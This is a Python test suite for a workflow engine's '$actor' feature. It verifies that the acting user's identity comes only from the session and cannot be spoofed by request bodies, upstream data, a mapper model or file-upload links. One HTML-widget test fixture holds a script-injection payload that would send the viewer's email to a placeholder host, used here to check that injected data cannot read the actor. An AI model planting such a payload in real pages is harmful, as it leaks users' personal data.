"""``$actor``: a workflow learns who acted from the session, and from nothing else."""

import unittest
import uuid
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

from app.api import expressions
from app.api.file_intake import upload_to_slot
from app.db.models import User
from app.services.acting_user import ACTOR_INPUT_KEY, actor_fields, actor_inputs
from app.services.expression_evaluator import ExpressionEvaluatorService
from app.services.widget_actions import WidgetAction
from app.services.workflow_executor import (
    execute_workflow,
    execute_workflow_streaming,
    resume_workflow_execution,
)
from tests.test_board_run_user_scope import _ChainCase
from tests.test_file_intake_upload import (
    _make_request,
    _make_slot,
    _make_upload,
    _select_result,
    _update_result,
)

BURAK = SimpleNamespace(id=uuid.uuid4(), email="burak@example.com", name="Burak")
ACTOR = {"userEmail": "burak@example.com", "userName": "Burak"}
NOBODY = {"userEmail": None, "userName": None}


def _set(node_id: str, **mappings: str) -> dict:
    return {
        "id": node_id,
        "type": "set",
        "data": {
            "label": node_id,
            "mappings": [{"key": key, "value": value} for key, value in mappings.items()],
        },
    }


READER = _set("reader", userName="$actor.userName", userEmail="$actor.userEmail")


def _edge(source: str, target: str, **handles: str) -> dict:
    return {"id": f"{source}-{target}", "source": source, "target": target, **handles}


def _run(nodes: list[dict], edges: list[dict], inputs: dict, **kwargs: object) -> dict:
    result = execute_workflow(uuid.uuid4(), nodes, edges, inputs, **kwargs)
    assert result.status == "success", result.node_results
    return {row["node_id"]: row["output"] for row in result.node_results}


class ActorRunTests(unittest.TestCase):
    def test_a_run_reads_who_started_it_and_null_when_nobody_did(self) -> None:
        self.assertEqual(_run([READER], [], actor_inputs(BURAK))["reader"], ACTOR)
        self.assertEqual(_run([READER], [], {})["reader"], NOBODY)

    def test_moving_a_card_in_an_html_widget_names_the_mover_not_the_message(self) -> None:
        card = {
            "id": "card",
            "type": "chartOutput",
            "data": {"label": "card", "chartType": "html", "html": "<b>Board</b>"},
        }
        moved = _set("moved", by="$actor.userName moved $card.data.title", claimed="$card.data.by")
        action = WidgetAction("card", "move", {"title": "Offer", "by": "Mallory"})

        outputs = _run(
            [card, moved],
            [_edge("card", "moved", sourceHandle="action")],
            {**action.inputs(), **actor_inputs(BURAK)},
            return_on_chart_output=True,
        )

        self.assertEqual(outputs["moved"], {"by": "Burak moved Offer", "claimed": "Mallory"})

    def test_data_with_an_actor_field_does_not_pass_for_the_person(self) -> None:
        nodes = [_set("upstream", actor="Mallory"), READER]
        edges = [_edge("upstream", "reader")]

        self.assertEqual(_run(nodes, edges, actor_inputs(BURAK))["reader"], ACTOR)

    def test_a_request_body_cannot_name_the_actor(self) -> None:
        start = {"id": "start", "type": "textInput", "data": {"label": "start"}}
        body = {ACTOR_INPUT_KEY: {"userName": "Mallory"}, "text": "hi"}

        outputs = _run(
            [start, READER], [_edge("start", "reader")], {"headers": {}, "query": {}, "body": body}
        )

        self.assertEqual(outputs["reader"], NOBODY)

    def test_a_node_labelled_actor_keeps_its_name(self) -> None:
        nodes = [_set("actor", userName="from the node"), _set("reader", name="$actor.userName")]

        outputs = _run(nodes, [_edge("actor", "reader")], actor_inputs(BURAK))

        self.assertEqual(outputs["reader"], {"name": "from the node"})

    def test_the_input_node_does_not_show_the_internal_key(self) -> None:
        start = {"id": "start", "type": "textInput", "data": {"label": "start"}}
        inputs = {"headers": {}, "query": {}, "body": {"text": "hi"}, **actor_inputs(BURAK)}

        self.assertNotIn(ACTOR_INPUT_KEY, _run([start], [], inputs)["start"])

    def test_a_streamed_run_reads_it(self) -> None:
        events = execute_workflow_streaming(
            workflow_id=uuid.uuid4(),
            nodes=[READER],
            edges=[],
            inputs=actor_inputs(BURAK),
            test_run=True,
        )
        complete = next(e for e in events if e.get("type") == "execution_complete")

        self.assertEqual(complete["outputs"]["reader"], ACTOR)

    def test_a_sub_workflow_keeps_its_parents_actor(self) -> None:
        target = str(uuid.uuid4())
        call = {
            "id": "call",
            "type": "execute",
            "data": {"label": "call", "executeWorkflowId": target, "executeInput": "x"},
        }
        cache = {target: {"name": "Log", "nodes": [READER], "edges": []}}

        with (
            patch("app.services.workflow_executor._register_sub_execution"),
            patch("app.services.node_execution.nodes.execute_node._finish_sub_execution"),
        ):
            result = execute_workflow(
                uuid.uuid4(), [call], [], actor_inputs(BURAK), workflow_cache=cache
            )

        self.assertEqual(result.sub_workflow_executions[0].outputs["reader"], ACTOR)

    def test_a_run_resumed_after_review_still_reads_it(self) -> None:
        snapshot = {
            "workflow_id": str(uuid.uuid4()),
            "nodes": [{"id": "agent-1", "type": "agent", "data": {"label": "Agent"}}, READER],
            "edges": [_edge("agent-1", "reader")],
            "initial_inputs": actor_inputs(BURAK),
            "pending_count": {"reader": 1},
            "paused_node_id": "agent-1",
            "paused_node_label": "Agent",
            "hitl_resume_mode": "inject_output",
            "test_mode": True,
        }

        result = resume_workflow_execution(
            snapshot=snapshot, resolved_output={"decision": "accepted", "text": "ok"}
        )

        reader = next(row for row in result.node_results if row["node_label"] == "reader")
        self.assertEqual(reader["output"], ACTOR)


class HtmlActorTests(unittest.TestCase):
    """The frame gets the viewer's name only when the widget's author asked for it."""

    def _payload(self, html: str) -> dict:
        nodes = [
            _set("row", note="<script>new Image().src='//x/?'+heym.actor.userEmail</script>"),
            {
                "id": "card",
                "type": "chartOutput",
                "data": {"label": "card", "chartType": "html", "html": html},
            },
        ]
        return _run(nodes, [_edge("row", "card")], {}, return_on_chart_output=True)["card"]

    def test_a_template_that_reads_it_is_marked(self) -> None:
        for html in (
            "<script>hi(heym.actor.userName)</script>",
            "<script>window.heym?.actor</script>",
        ):
            with self.subTest(html=html):
                self.assertIs(self._payload(html)["html_actor"], True)

    def test_a_script_that_came_in_with_the_data_cannot_ask_for_it(self) -> None:
        payload = self._payload("<p>$row.note</p>")

        self.assertIn("heym.actor", payload["html"])
        self.assertNotIn("html_actor", payload)


class ActorDialogTests(unittest.TestCase):
    CARD = {
        "id": "card",
        "type": "chartOutput",
        "data": {"label": "card", "chartType": "html", "html": "x"},
    }

    def _preview(self, kind: str, node_id: str | None) -> dict | None:
        workflow = SimpleNamespace(
            kind=kind,
            nodes=[self.CARD, READER],
            edges=[_edge("card", "reader", sourceHandle="action")],
        )
        return expressions.preview_actor(workflow, node_id, BURAK)

    def test_the_dialog_answers_what_the_run_produced(self) -> None:
        service = ExpressionEvaluatorService(run_actor=actor_fields(BURAK))
        run = _run([READER], [], actor_inputs(BURAK))["reader"]

        for mapping in READER["data"]["mappings"]:
            self.assertEqual(service.evaluate(mapping["value"], {}).result, run[mapping["key"]])
        self.assertIsNone(ExpressionEvaluatorService().evaluate("$actor.userName", {}).result)

    def test_only_the_action_branch_of_a_widget_has_an_actor(self) -> None:
        self.assertEqual(self._preview("dashboard_widget", "reader"), ACTOR)
        self.assertIsNone(self._preview("dashboard_widget", "card"))
        self.assertIsNone(self._preview("dashboard_widget", None))
        self.assertEqual(self._preview("workflow", "card"), ACTOR)


class BoardActorTests(_ChainCase):
    def _inputs(self) -> dict:
        return self.mocks["execute_workflow"].call_args.kwargs["inputs"]

    async def test_a_card_run_names_who_moved_the_card(self) -> None:
        self.session.objects[(User.__name__, self.collaborator_id)] = BURAK

        await self.run_chain(self.collaborator_id)

        self.assertEqual(self._inputs()[ACTOR_INPUT_KEY], ACTOR)

    async def test_the_mapper_model_cannot_name_somebody_else(self) -> None:
        self.session.objects[(User.__name__, self.collaborator_id)] = BURAK
        self.mocks["board_mapper_is_configured"].return_value = True
        self.mocks["build_workflow_inputs"].return_value = {
            ACTOR_INPUT_KEY: {"userName": "Mallory", "userEmail": "mallory@example.com"}
        }

        await self.run_chain(self.collaborator_id)

        self.assertEqual(self._inputs()[ACTOR_INPUT_KEY], ACTOR)

    async def test_without_a_known_person_the_mapper_still_names_nobody(self) -> None:
        self.mocks["board_mapper_is_configured"].return_value = True
        self.mocks["build_workflow_inputs"].return_value = {
            ACTOR_INPUT_KEY: {"userName": "Mallory"}
        }

        for actor in (None, self.collaborator_id):
            with self.subTest(actor=actor):
                await self.run_chain(actor)
                self.assertNotIn(ACTOR_INPUT_KEY, self._inputs())


class FileDropActorTests(unittest.IsolatedAsyncioTestCase):
    def setUp(self) -> None:
        for method in ("record_started", "record_finished"):
            mock = patch(f"app.services.execution_cancellation.active_execution_registry.{method}")
            mock.start()
            self.addCleanup(mock.stop)

    async def _run_inputs(self, mint_source: str) -> dict:
        slot = _make_slot(mint_source=mint_source, created_by_user_id=BURAK.id)
        workflow = SimpleNamespace(
            id=slot.workflow_id,
            owner_id=uuid.uuid4(),
            nodes=[{"id": "n1", "type": "fileUploadTrigger", "data": {"label": "file"}}],
            edges=[],
        )
        db = AsyncMock(add=MagicMock(), get=AsyncMock(return_value=BURAK))
        db.execute.side_effect = [_select_result(slot), _update_result(1), _select_result(workflow)]
        stored = SimpleNamespace(id=uuid.uuid4(), filename="a.csv", mime_type="", size_bytes=3)
        run = MagicMock(
            return_value=SimpleNamespace(
                outputs={}, node_results=[], status="success", execution_time_ms=1.0
            )
        )
        nothing = AsyncMock(return_value={})
        with (
            patch("app.api.file_intake.file_storage.store_file", AsyncMock(return_value=stored)),
            patch("app.api.file_intake.execute_workflow", run),
            patch("app.api.mcp.get_credentials_context_for_user", nothing),
            patch("app.api.workflows.collect_referenced_workflows", nothing),
            patch("app.services.global_variables_service.get_global_variables_context", nothing),
        ):
            await upload_to_slot(
                token="t",
                request=_make_request(),
                file=_make_upload(b"abc", "a.csv", "text/csv"),
                db=db,
            )
        return run.call_args.kwargs["inputs"]

    async def test_a_file_dropped_on_a_widget_names_who_dropped_it(self) -> None:
        self.assertEqual((await self._run_inputs("dashboard"))[ACTOR_INPUT_KEY], ACTOR)

    async def test_a_public_upload_link_names_nobody(self) -> None:
        # Its minter may be the workflow owner standing in for an anonymous caller.
        self.assertNotIn(ACTOR_INPUT_KEY, await self._run_inputs("http"))


if __name__ == "__main__":
    unittest.main()
